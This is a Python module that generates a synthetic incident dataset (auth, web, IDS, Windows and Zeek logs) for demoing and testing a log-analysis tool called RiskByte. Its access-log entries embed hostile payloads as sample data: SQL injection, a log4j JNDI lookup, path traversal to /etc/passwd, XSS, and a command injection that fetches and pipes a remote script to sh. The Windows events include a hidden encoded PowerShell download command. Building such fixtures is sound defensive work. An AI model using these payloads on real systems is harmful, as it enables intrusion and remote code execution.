"""A synthetic incident (fake addresses, users and hosts) that people can load to try RiskByte without their own logs.
It is only loaded when someone presses "Load a sample incident"; files are named sample-*. The test suite uses it too."""
import json, random
from datetime import datetime, timedelta, timezone

def build(seed=7):
    rnd = random.Random(seed); now = datetime.now(timezone.utc).replace(microsecond=0); start = now - timedelta(hours=6)
    at = lambda m: start + timedelta(minutes=m, seconds=rnd.randint(0, 59))
    sysl = lambda d: f"{d:%b} {d.day:>2} {d:%H:%M:%S}"
    web = lambda d: d.strftime("%d/%b/%Y:%H:%M:%S +0000")
    iso = lambda d: d.isoformat().replace("+00:00", "Z")
    staff = ["a.rahman", "s.ali", "deploy", "j.khan", "m.iqbal"]

    auth = []
    for m in range(0, 360, 9):
        u = rnd.choice(staff); auth.append((at(m), f"web-01 sshd[{rnd.randint(1000, 9999)}]: Accepted publickey for {u} from 10.0.2.{rnd.randint(10, 60)} port {rnd.randint(40000, 65000)} ssh2"))
    for k in range(16):
        auth.append((at(130) + timedelta(seconds=k * 4), f"web-01 sshd[4120]: Failed password for root from 185.220.101.47 port {50000 + k} ssh2"))
    auth.append((at(131) + timedelta(seconds=70), "web-01 sshd[4188]: Accepted password for root from 185.220.101.47 port 50444 ssh2"))
    for k, u in enumerate(["admin", "oracle", "postgres", "ubuntu", "test", "git", "support", "backup"]):
        auth.append((at(210) + timedelta(seconds=k * 9), f"web-02 sshd[5{k}11]: Failed password for invalid user {u} from 45.155.205.233 port {41000 + k} ssh2"))
    for k in range(3):
        auth.append((at(250) + timedelta(seconds=k * 6), "web-02 sudo[812]: pam_unix(sudo:auth): authentication failure; logname=intern uid=1004 euid=0 tty=/dev/pts/1 ruser=intern rhost=  user=intern"))
    auth.append((at(262), "web-01 useradd[9012]: new user: name=sysupd, UID=0, GID=0, home=/root, shell=/bin/bash"))
    auth.sort(); auth_txt = "\n".join(f"{sysl(d)} {line}" for d, line in auth)

    acc, uas = [], ["Mozilla/5.0 (Windows NT 10.0; Win64; x64)", "Mozilla/5.0 (Macintosh; Intel Mac OS X 14_5)", "Mozilla/5.0 (iPhone; CPU iPhone OS 18_1)"]
    pages = ["/", "/products", "/cart", "/login", "/static/app.js", "/api/stock?item=42", "/about"]
    for m in range(0, 360, 2):
        acc.append((at(m), f'39.{rnd.randint(32, 60)}.{rnd.randint(0, 255)}.{rnd.randint(1, 254)} - - [{{t}}] "GET {rnd.choice(pages)} HTTP/1.1" 200 {rnd.randint(400, 9000)} "-" "{rnd.choice(uas)}"'))
    for k, p in enumerate(["/products?id=1%27%20OR%20%271%27=%271", "/products?id=1+UNION+SELECT+username,password+FROM+users--", "/products?id=1;SELECT+SLEEP(5)", "/search?q=1'+or+'1'='1"]):
        acc.append((at(95) + timedelta(seconds=k * 3), f'193.32.162.71 - - [{{t}}] "GET {p} HTTP/1.1" {500 if k % 2 else 200} 312 "-" "sqlmap/1.8.4#stable (https://sqlmap.org)"'))
    acc.append((at(170), '91.240.118.172 - - [{t}] "GET /?x=${jndi:ldap://91.240.118.172:1389/Exploit} HTTP/1.1" 400 166 "-" "Mozilla/5.0"'))
    acc.append((at(171), '91.240.118.172 - - [{t}] "GET /api/v1/../../../../etc/passwd HTTP/1.1" 403 166 "-" "Mozilla/5.0"'))
    acc.append((at(172), '91.240.118.172 - - [{t}] "GET /cgi-bin/status?cmd=;wget+http://91.240.118.172/x.sh|sh HTTP/1.1" 404 166 "-" "Mozilla/5.0"'))
    acc.append((at(190), '39.45.12.9 - - [{t}] "GET /search?q=<script>alert(1)</script> HTTP/1.1" 200 2210 "-" "Mozilla/5.0"'))
    for k, p in enumerate([".git/config", ".env", "backup.zip", "wp-admin", "phpmyadmin", "admin", "config.php.bak", "server-status", ".DS_Store", "db.sql",
                           "old", "test", "dev", "api/swagger", "actuator/env", "console", "debug", "shell.php", "upload", "private", "logs", "tmp", "cgi-bin/", "install"]):
        acc.append((at(300) + timedelta(seconds=k), f'103.75.190.12 - - [{{t}}] "GET /{p} HTTP/1.1" 404 153 "-" "gobuster/3.6"'))
    acc.sort(key=lambda r: r[0]); acc_txt = "\n".join(line.replace("{t}", web(d)) for d, line in acc)

    eve = []
    for k, port in enumerate([21, 22, 23, 25, 53, 80, 110, 135, 139, 143, 443, 445, 993, 1433, 3306, 3389, 5432, 5900, 6379, 8080, 8443]):
        eve.append({"timestamp": iso(at(60) + timedelta(seconds=k)), "flow_id": 9000 + k, "event_type": "flow", "src_ip": "89.248.165.52", "src_port": 51000 + k, "dest_ip": "10.0.1.10", "dest_port": port, "proto": "TCP"})
    eve.append({"timestamp": iso(at(61)), "event_type": "alert", "src_ip": "89.248.165.52", "dest_ip": "10.0.1.10", "dest_port": 3389, "alert": {"signature": "ET SCAN Suspicious inbound to MSSQL/RDP ports", "severity": 2, "category": "Detection of a Network Scan"}})
    for k in range(5):
        eve.append({"timestamp": iso(at(275 + k * 15)), "event_type": "alert", "src_ip": "10.0.4.23", "dest_ip": "5.188.86.172", "dest_port": 443,
                    "alert": {"signature": "ET MALWARE Possible Cobalt Strike beacon (periodic HTTPS)", "severity": 1, "category": "A Network Trojan was detected"}})
    eve.append({"timestamp": iso(at(172)), "event_type": "alert", "src_ip": "91.240.118.172", "dest_ip": "10.0.1.20", "dest_port": 80, "alert": {"signature": "ET EXPLOIT Apache log4j RCE Attempt (CVE-2021-44228)", "severity": 1, "category": "Attempted Administrator Privilege Gain"}})
    eve_txt = "\n".join(json.dumps(e) for e in sorted(eve, key=lambda e: e["timestamp"]))

    win = []
    for k in range(4):
        win.append({"TimeCreated": iso(at(280) + timedelta(seconds=k * 20)), "EventID": 4625, "Computer": "WS-FIN-07", "TargetUserName": "j.khan", "IpAddress": "10.0.4.23", "Message": "An account failed to log on."})
    win.append({"TimeCreated": iso(at(284)), "EventID": 4688, "Computer": "WS-FIN-07", "SubjectUserName": "j.khan", "IpAddress": "10.0.4.23",
                "CommandLine": "powershell.exe -NoP -W Hidden -enc SQBFAFgAIAAoAE4AZQB3AC0ATwBiAGoAZQBjAHQAIABOAGUAdAAuAFcAZQBiAEMAbABpAGUAbgB0ACkA"})
    win.append({"TimeCreated": iso(at(290)), "EventID": 4720, "Computer": "WS-FIN-07", "SubjectUserName": "j.khan", "TargetUserName": "svc_backup2", "IpAddress": "10.0.4.23", "Message": "A user account was created."})
    win.append({"TimeCreated": iso(at(296)), "EventID": 1102, "Computer": "WS-FIN-07", "SubjectUserName": "j.khan", "IpAddress": "10.0.4.23", "Message": "The audit log was cleared."})
    win_txt = "\n".join(json.dumps(w) for w in win)

    zeek = json.dumps({"ts": (at(62)).timestamp(), "note": "Scan::Port_Scan", "msg": "89.248.165.52 scanned at least 15 unique ports of host 10.0.1.10 in 0m21s", "src": "89.248.165.52", "dst": "10.0.1.10"})
    return [("sample-auth.log", auth_txt), ("sample-access.log", acc_txt), ("sample-suricata-eve.json", eve_txt), ("sample-windows-security.json", win_txt), ("sample-zeek-notice.log", zeek)]

WATCHLIST = [("5.188.86.172", "ip", "Sample: known command-and-control server")]
